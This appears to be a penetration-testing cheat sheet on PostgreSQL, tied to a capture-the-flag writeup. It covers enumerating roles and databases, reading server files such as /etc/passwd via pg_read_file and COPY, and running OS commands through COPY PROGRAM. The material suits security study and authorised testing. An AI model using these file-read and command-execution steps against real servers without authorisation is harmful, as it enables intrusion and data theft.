---
title: "PostgreSQL Cheat Sheet: Enumeration, Access and Attack Paths"
description: "Enumerate PostgreSQL roles and data, then check server-file and server-program privileges before attempting file access or command execution."
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# PostgreSQL

**Default ports:** 5432/TCP; configurable

Enumerate PostgreSQL roles and data, then check server-file and server-program privileges before attempting file access or command execution.

## Quick start

{% code title="Bash variables" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=5432
USER=analyst
```
{% endcode %}


{% code title="Connect to an existing database with a password prompt" overflow="wrap" %}
```bash
psql "host=$TARGET port=$PORT user=$USER dbname=postgres" -W
```
{% endcode %}


<details open>

<summary>Identity, roles and database contents</summary>

{% code title="psql console: list databases, roles and tables" overflow="wrap" %}
```text
\conninfo
\l
\du
\c appdb
\dt *.*
```
{% endcode %}


{% code title="SQL: inspect identity and dangerous role membership" overflow="wrap" %}
```sql
SELECT version(), current_user, session_user;
SELECT rolname, rolsuper FROM pg_roles WHERE rolname = current_user;
SELECT pg_has_role(current_user, 'pg_read_server_files', 'MEMBER') AS file_read,
       pg_has_role(current_user, 'pg_execute_server_program', 'MEMBER') AS program_exec;
```
{% endcode %}


Superusers can perform these operations without explicit role membership. `MEMBER` reports membership, while inheritance, SET ROLE and explicit function grants can affect effective access.

</details>

<details open>

<summary>Read files from the database server</summary>

{% code title="SQL: read a bounded part of a text file" overflow="wrap" %}
```sql
SELECT pg_read_file('/etc/passwd', 0, 4096);
```
{% endcode %}


{% code title="SQL: alternate file read through COPY" overflow="wrap" %}
```sql
CREATE TEMP TABLE audit_file(line text);
COPY audit_file FROM '/etc/passwd';
SELECT * FROM audit_file;
DROP TABLE audit_file;
```
{% endcode %}


Arbitrary server-file access needs suitable privileges and OS read access. `pg_read_file` also has function-execution and path restrictions. COPY reads server-side; psql `\copy` reads from the client. COPY parses a data format, so it is unsuitable for arbitrary binary files.

</details>

<details open>

<summary>Command execution with COPY PROGRAM</summary>

{% code title="SQL: run id and retrieve its output" overflow="wrap" %}
```sql
CREATE TEMP TABLE audit_exec(output text);
COPY audit_exec FROM PROGRAM 'id';
SELECT * FROM audit_exec;
DROP TABLE audit_exec;
```
{% endcode %}


Requires superuser or effective `pg_execute_server_program` privileges and table permissions. The command runs on the database host as its OS service account. This Linux proof mirrors the Toolbox technique; adapt the command to the server OS. DROP only the temporary table created for this check.

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| no pg_hba.conf entry | Check source-address policy, database/user combination and TLS requirements. |
| Database does not exist | Specify a discovered database explicitly; psql otherwise often chooses the username. |
| Must be superuser or have a server role | The login lacks that file/program capability; continue with accessible data rather than assuming RCE. |

## References and next steps

- [PostgreSQL COPY privileges and server-side behavior](https://www.postgresql.org/docs/current/sql-copy.html)
- [PostgreSQL file-access functions](https://www.postgresql.org/docs/current/functions-admin.html#FUNCTIONS-ADMIN-GENFILE)
- [psql connection and meta-commands](https://www.postgresql.org/docs/current/app-psql.html)
- [COPY PROGRAM: Toolbox](../hackthebox/windows-easy/toolbox-hackthebox-writeup.md)
